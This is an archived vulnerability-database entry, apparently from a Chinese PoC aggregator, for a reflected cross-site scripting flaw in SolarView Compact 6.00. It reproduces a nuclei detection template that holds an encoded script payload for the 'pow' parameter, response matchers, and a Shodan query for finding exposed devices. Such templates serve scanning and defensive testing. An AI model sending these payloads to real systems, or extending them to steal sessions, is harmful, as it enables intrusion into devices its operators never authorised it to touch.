---
title: 'solarview-compact-pow-xss: SolarView Compact 6.00 - ''pow'' Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: contec
product: SolarView Compact
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/solarview-compact-pow-xss.yaml
biupoc_url: https://poc.biu.life/ti/e5izCMqECgJATzfOCG6pif5ZEDFV51V1aL8I0O8L8OEIgE7_2art72M1outeHYbkJdPoxDTL0dMEddgw_D_nFeM7xNqO9Gx76qC0YkqSim90ejMRToRNHm963986
references: []
---

# solarview-compact-pow-xss: SolarView Compact 6.00 - 'pow' Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/e5izCMqECgJATzfOCG6pif5ZEDFV51V1aL8I0O8L8OEIgE7_2art72M1outeHYbkJdPoxDTL0dMEddgw_D_nFeM7xNqO9Gx76qC0YkqSim90ejMRToRNHm963986) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SolarView Compact
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

SolarView Compact version 6.00 contains a cross-site scripting vulnerability in the 'pow' parameter to Solar_SlideSub.php.

## PoC

```yaml
id: solarview-compact-pow-xss

info:
  name: SolarView Compact 6.00 - 'pow' Cross-Site Scripting
  author: For3stCo1d
  severity: high
  description: |
    SolarView Compact version 6.00 contains a cross-site scripting vulnerability in the 'pow' parameter to Solar_SlideSub.php.
  impact: |
    Successful exploitation of this vulnerability could allow an attacker to execute arbitrary JavaScript code in the context of the victim's browser, potentially leading to session hijacking, defacement, or theft of sensitive information.
  remediation: |
    Apply the latest patch or upgrade to a non-vulnerable version of SolarView Compact.
  reference:
    - https://www.exploit-db.com/exploits/50968
    - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2022-29301
    - https://github.com/ARPSyndicate/cvemon
    - https://github.com/ARPSyndicate/kenzer-templates
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:-244067125
  tags: xss,solarview,edb,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/Solar_SlideSub.php?id=4&play=1&pow=sds%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E%3C%22&bgcolor=green'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<script>alert(document.domain)</script><"">'
          - 'SolarView'
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c3d826c3dd8105da6805ed8ca89ea6f1660ad7c0e3684a5dbeeb00281677f1de02202c141d402e9e987f37c09e134ffa2464317b55d007806dc9272c740244cac9d3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_solarview-compact-pow-xss-solarview-compact-6-00-pow-cross-site-scripting.yaml`](../../pocs/2026/2026_solarview-compact-pow-xss-solarview-compact-6-00-pow-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/solarview-compact-pow-xss.yaml
- 无
